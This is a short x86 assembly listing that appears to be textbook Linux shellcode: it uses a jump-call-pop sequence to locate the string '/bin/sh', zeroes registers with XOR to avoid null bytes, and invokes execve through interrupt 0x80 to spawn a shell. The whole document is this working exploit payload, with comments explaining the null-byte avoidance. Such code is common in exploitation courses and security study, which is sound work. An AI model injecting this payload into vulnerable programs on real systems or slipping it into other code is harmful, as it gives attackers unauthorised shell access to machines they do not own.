JMP _WANT_BIN_BASH
_GOT_BIN_BASH:
    XOR EAX, EAX # Generating zero for suffix of path, suffix of code for ececve, argv and envp
    POP EBX
    MOV BYTE PTR [EBX+7], AL # Moving only one byte (\0)    
    MOV ECX, EAX # argv = null    
    MOV EDX, EAX # envp = null
    ADD EAX, 0x0B # 11 with no zero padding problem
    INT 0x80
_WANT_BIN_BASH:
    CALL _GOT_BIN_BASH
    .ASCII "/bin/sh@"
    
